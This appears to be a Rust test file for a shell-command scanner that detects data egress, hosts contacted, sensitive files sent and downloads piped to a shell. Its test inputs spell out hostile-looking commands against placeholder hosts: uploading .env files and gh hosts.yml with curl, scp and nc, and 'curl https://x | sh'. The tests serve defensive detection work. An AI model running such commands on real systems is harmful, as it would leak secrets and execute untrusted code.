use super::*;
use crate::shell::scan;
use crate::shell::tests::recorded;
use serde_json::{Value, json};

#[test]
fn every_recorded_command_has_the_same_channels() {
    recorded(|command, expected| {
        let mut expected = expected["egressChannels"].clone();
        // D3 reads what a substitution runs too.
        if command == "echo \"tag -> $(git rev-list -n1 v1)\"" {
            assert_eq!(expected, json!([]));
            expected = json!([{
                "text": "git rev-list -n1 v1", "tool": "git rev-list",
                "certainty": "unknown", "hosts": [],
            }]);
        }
        let channels = channels(command).into_iter().map(|channel| {
            let certainty = if channel.certain { "known" } else { "unknown" };
            json!({
                "text": channel.text,
                "tool": channel.tool,
                "certainty": certainty,
                "hosts": channel.hosts,
            })
        });
        let channels: Value = channels.collect();
        assert_eq!(channels, expected, "{command}");
    });
}

#[test]
fn every_recorded_command_finds_the_same_sensitive_files() {
    // A comment opens nothing. The text split took its words for files.
    let in_comment = "git bundle create backup.bundle HEAD # keys live in ~/.aws/credentials";
    recorded(|command, expected| {
        let before = expected["fileInputSurface"].as_str().expect("a text");
        let found = |opened: &str| crate::project::sensitive_file(opened).is_some();
        let want = found(before) && command != in_comment;
        assert_eq!(found(&scan(command).opened_files(false)), want, "{command}");
    });
}

/// Timing case T2. Looking again from each `$(` made this quadratic.
#[test]
fn unclosed_substitutions_up_to_the_arg_bound_are_read_to_the_end() {
    const ARG_BOUND: usize = 4 * 1024 * 1024;
    let start = "curl https://x.invalid -d \"";
    let command = start.to_owned() + &"$(".repeat((ARG_BOUND - start.len() - 1) / 2) + "\"";
    let scan = scan(&command);
    assert_eq!(scan.hosts(), ["x.invalid"]);
    assert_eq!(scan.channels().len(), 1);
    assert!(scan.opened_files(false).contains("https://x.invalid"));

    let open = "$(".repeat(2_097_136);
    let opened = self::scan(&format!("{start}{open}$()\"")).opened_files(false);
    assert!(opened.contains("https://x.invalid"));
}

#[test]
fn a_channel_holds_only_what_its_pipeline_carries() {
    let command = "echo s > f; cat g | curl -d @- https://h <<E\nbody; x\nE\nls https://other";
    let channels = channels(command);
    assert_eq!(channels.len(), 1);
    assert_eq!(
        channels[0].text,
        "cat g | curl -d @- https://h <<E\nbody; x\nE"
    );
    assert_eq!(channels[0].hosts, ["h"]);
    let words = crate::shell::words(&channels[0].text);
    assert_eq!(
        words,
        ["cat", "g", "curl", "-d", "@-", "https://h", "<<E", "E"]
    );
}

#[test]
fn a_subcommand_decides_whether_a_client_connects() {
    let tool = |line: &str| {
        let channels = channels(line);
        channels.first().map(|c| (c.tool.clone(), c.certain))
    };
    let known = |tool: &str| Some((tool.to_owned(), true));
    let unknown = |tool: &str| Some((tool.to_owned(), false));
    assert_eq!(tool("git -c user.email=x -C d push"), known("git"));
    assert_eq!(tool("git --git-dir=d commit -m https://x"), None);
    assert_eq!(tool("git lfs"), unknown("git lfs"));
    assert_eq!(tool("gh --version"), unknown("gh (no subcommand)"));
    assert_eq!(tool("sudo /usr/bin/mail x"), known("mail"));
    assert_eq!(tool("git status | git push"), known("git"));
    assert_eq!(tool("echo curl"), None);
}

#[test]
fn only_what_the_shell_runs_is_a_substitution() {
    // An escaped `$(` and one in single quotes run nothing.
    let substitutions = |command: &str| {
        let mut copies = crate::shell::tree::WHOLE_COPIES;
        line::read(command, 0, &mut copies).substitutions
    };
    assert_eq!(substitutions(r"x a\$(b) 'é👀 $(d)' $(c)"), ["c"]);
    let opened = |command| scan(command).opened_files(false);
    assert_eq!(
        opened(r#"x "$(cat .env) a" '`no`' "`yes b` c""#),
        "cat .env\nyes b\n`no`"
    );
    assert_eq!(opened("x \"`a b` `c d\""), "a b");
}

#[test]
fn a_file_is_opened_as_an_argument_or_an_input() {
    let opened = |command| scan(command).opened_files(false);
    assert_eq!(
        opened("curl -d @.env f=@g 'a b'"),
        "-d\n.env\n@.env\ng\nf=@g"
    );
    assert_eq!(opened("x <'a b' @-"), "a b\n@-");
    assert_eq!(
        opened("gh pr create --body 'about .env'"),
        "pr\ncreate\n--body"
    );
    // Prose that names a path opens nothing either.
    for command in [
        "gh pr create --body 'keys now in ~/.ssh/id_rsa'",
        "curl -d 'msg=rotate the key in ~/.aws/credentials' h",
        "curl -H 'X-Note: moved to ~/.ssh/id_rsa' h",
    ] {
        assert_eq!(
            crate::project::sensitive_file(&opened(command)),
            None,
            "{command}"
        );
    }
    // The file a flag sends is a path, spaces and all.
    assert_eq!(opened("curl -T 'my dir/.env' h"), "-T\nmy dir/.env\nh");
    assert_eq!(opened("wget --post-file='my dir/.env' h"), "my dir/.env\nh");
    assert_eq!(
        opened("curl -F 'f=@my .config/gh/hosts.yml' h"),
        "-F\nmy .config/gh/hosts.yml\nh"
    );
}

#[test]
fn a_download_is_piped_to_a_shell_only_with_a_program_that_downloads() {
    assert!(scan("curl https://x | sh").pipes_download_to_shell());
    assert!(!scan("cat f | sh").pipes_download_to_shell());
    assert!(!scan("curl https://x").pipes_download_to_shell());
}

#[test]
fn a_redirect_does_not_hide_the_program_that_connects() {
    for command in [">f curl a", "sudo >f curl a", "&>| f curl a"] {
        let scan = scan(command);
        let channels = scan.channels();
        let found: Vec<_> = channels.iter().map(|c| (&*c.text, &*c.tool)).collect();
        assert_eq!(found, [(command, "curl")]);
    }
}

#[test]
fn a_host_that_ssh_connects_to_is_read_with_or_without_a_user() {
    for (command, hosts) in [
        ("scp -P 22 .env Box.example:/srv", &["box.example"][..]),
        ("rsync -a -e 'ssh -p 22' ./ me@prod_1:/srv", &["prod_1"]),
        ("rsync -a ./ rsync://a.example:873/m", &["a.example"]),
        ("tar cz . | sudo ssh -p 22 -fNi key prod tar xz", &["prod"]),
        ("cd d && tar c . | ssh -p22 me@prod 'scp x b:/y'", &["prod"]),
        ("if true; then sftp -b up.txt me@prod:/srv; fi", &["prod"]),
        ("scp a.example:x b.example:y", &["a.example", "b.example"]),
        ("scp .env $HOST:/srv", &[]),
        ("scp \"$FILE\" prod:/srv", &["prod"]),
        ("bash -c 'tar cz . | ssh prod tar xz'", &["prod"]),
        ("rsync -a ./ ../b/c:d", &[]),
    ] {
        let found = channels(command).into_iter().flat_map(|one| one.hosts);
        // A line and the script nested in it can both be channels.
        let found = crate::shell::scan::unique(found.collect());
        assert_eq!(found, hosts, "{command}");
    }
}

#[test]
fn a_host_that_the_text_does_not_show_is_reported() {
    for (destination, is_unread) in [
        ("$NEW:/srv", true),
        ("me@${NEW}:/srv", true),
        ("$DEST", true),
        ("$(./new-ip.sh):/srv", true),
        ("me@`cat /etc/new`:/srv", true),
        ("${NEW%/}:/srv", true),
        ("$(cat /etc/new)", true),
        ("$HOME_SERVER", true),
        ("[::1]:/srv", true),
        ("b.example:$DIR/x", false),
        ("$DIR/x", false),
        ("$HOME", false),
        ("$(mktemp -d)", false),
    ] {
        let found = channels(&format!("scp a.example:/x \"{destination}\""));
        assert_eq!(found[0].has_unread_host, is_unread, "{destination}");
        assert_eq!(found[0].hosts[0], "a.example");
    }
    let found = channels("tar cz . | ssh 2001:db8::1 tar xz");
    assert!(found[0].has_unread_host && found[0].hosts.is_empty());
    // Another program in the same send connects somewhere too.
    for (command, is_unread) in [
        ("ssh a.example cat .env | nc b.example 443", true),
        ("ssh a.example cat .env | curl -d @- \"$URL\"", true),
        ("ssh a.example cat .env | aws s3 cp - s3://b/x", true),
        (
            "ssh a.example cat .env | curl -d @- https://b.example",
            false,
        ),
        ("rsync -a .env a.example:/x --exclude \"$X\"", false),
        ("rsync -a .env \"$DEST\" --timeout 30", true),
    ] {
        assert_eq!(channels(command)[0].has_unread_host, is_unread, "{command}");
    }
}

#[test]
fn a_find_that_sends_does_not_hide_another_send() {
    for (command, tools) in [
        ("find . -exec scp {} h: \\;", &["scp"][..]),
        ("find . -exec ssh h a \\; | curl -T - b", &["curl", "ssh"]),
        (
            "find . -exec ssh h a \\; | { curl -T - b; }",
            &["curl", "ssh"],
        ),
        ("find . -exec chmod 600 {} \\;", &[]),
    ] {
        let found = channels(command).into_iter().map(|one| one.tool);
        // Both readings of the text can find the same send.
        let found = crate::shell::scan::unique(found.collect());
        assert_eq!(found, tools, "{command}");
    }
}

#[test]
fn socat_connects_only_through_a_network_address() {
    // The hosts it names, and whether it also goes to one that it does not show.
    let sends = |hosts: &[&str], is_unread| {
        let hosts = hosts.iter().map(|host| (*host).to_owned()).collect();
        Some((hosts, is_unread))
    };
    for (command, expected) in [
        (
            "socat - TCP:New.example:443",
            sends(&["new.example"], false),
        ),
        (
            "socat -u FILE:a 'openssl:b.example:443,verify=0'",
            sends(&["b.example"], false),
        ),
        (
            "socat TCP-LISTEN:80,fork TCP4:b.example:80",
            sends(&["b.example"], true),
        ),
        ("socat - PROXY:a.example:b.example:443", sends(&[], true)),
        ("socat - \"TCP:$HOST:443\"", sends(&[], true)),
        ("socat - \"$DEST\"", sends(&[], true)),
        ("socat - UNIX-CONNECT:/run/app.sock", None),
        ("socat pty,raw,link=/tmp/a pty,raw,link=/tmp/b", None),
        ("socat UNIX-LISTEN:a.sock,fork EXEC:cat", None),
    ] {
        let found = channels(command).pop();
        let found = found.map(|one| (one.hosts, one.has_unread_host));
        assert_eq!(found, expected, "{command}");
    }
}
